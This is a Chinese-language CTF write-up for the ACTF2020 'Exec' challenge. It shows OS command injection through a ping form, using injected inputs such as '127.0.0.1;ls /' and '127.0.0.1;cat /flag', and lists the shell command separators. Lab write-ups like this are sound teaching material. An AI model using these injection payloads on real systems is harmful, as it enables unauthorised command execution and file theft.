+++
title = '[ACTF2020 新生赛]Exec'
date = 2026-12-24T11:55:00+08:00
draft = false
categories = ['学习笔记', 'CTFwriteup']
summary = 'ACTF2020 新生赛的一道 OS 命令注入基础题：页面提供了一个 ping 功能，输入 127.0.0.1;ls 就能把 ping 和 ls 拼在一起执行；用分号连接命令依次查看当前目录和根目录，最后 cat /flag 直接回显 flag。'
showToc = true
+++

这是一道 OS 命令注入（RCE）的基础题，主要考查 shell 命令连接符的用法。

## 页面功能：ping 一个地址

打开题目，页面非常简单：一个输入框提示「请输入需要ping的地址」，下面是一个 PING 按钮和回显区域。

先输入 `127.0.0.1` 测试，可以正常 ping 通：

![输入 127.0.0.1 后，页面正常回显 PING 127.0.0.1 的结果](/images/posts/actf2020-exec/01-ping-127.png)

```text
PING 127.0.0.1 (127.0.0.1): 56 data bytes
```

## 用分号拼接命令

页面既然能执行 ping，后端大概率是把输入直接拼进了 shell 命令里（类似 `ping ... <输入>`）。如果输入里能带上 shell 命令连接符，就可以在 ping 后面再接一条命令一起执行。

尝试添加命令连接符，输入：

```bash
127.0.0.1;ls
```

`;` 表示顺序执行：不管前一条 `ping` 成不成功，都会接着执行后面的 `ls`。结果回显里在 ping 的信息之后多出了一行 `index.php`：

![输入 127.0.0.1;ls，回显中多出 index.php](/images/posts/actf2020-exec/02-semicolon-ls.png)

说明分号没有被过滤，命令注入成功，而且当前目录下有一个 `index.php`。

## 查看根目录

很多题会选择把 flag 放在根目录下，于是直接 `127.0.0.1;ls /` 去看根目录：

```bash
127.0.0.1;ls /
```

回显列出了根目录下的文件：

```text
bin
dev
etc
flag
home
lib
media
mnt
opt
proc
root
run
sbin
srv
sys
tmp
usr
var
```

其中有一个 `flag` 文件：

![输入 127.0.0.1;ls /，根目录下发现 flag 文件](/images/posts/actf2020-exec/03-ls-root.png)

## 读取 flag

既然根目录下有 `flag`，直接用 `cat` 读出来即可：

```bash
127.0.0.1;cat /flag
```

页面直接回显了 flag。

## 小结

- 后台把用户输入直接拼进系统命令执行、又没有过滤 shell 元字符时，就可能造成命令注入；
- 常用的 shell 命令连接符：
  - `;`：顺序执行，前一条成功与否都会执行后一条；
  - `|`：管道，把前一条命令的输出交给后一条；
  - `&&`：前一条成功才执行后一条；
  - `||`：前一条失败才执行后一条；
  - `&`：把命令放到后台执行；
- 拿到命令执行后，先 `ls` 看看当前目录，再 `ls /` 看看根目录，本题的 flag 就放在根目录的 `/flag`，`cat /flag` 直接拿到。
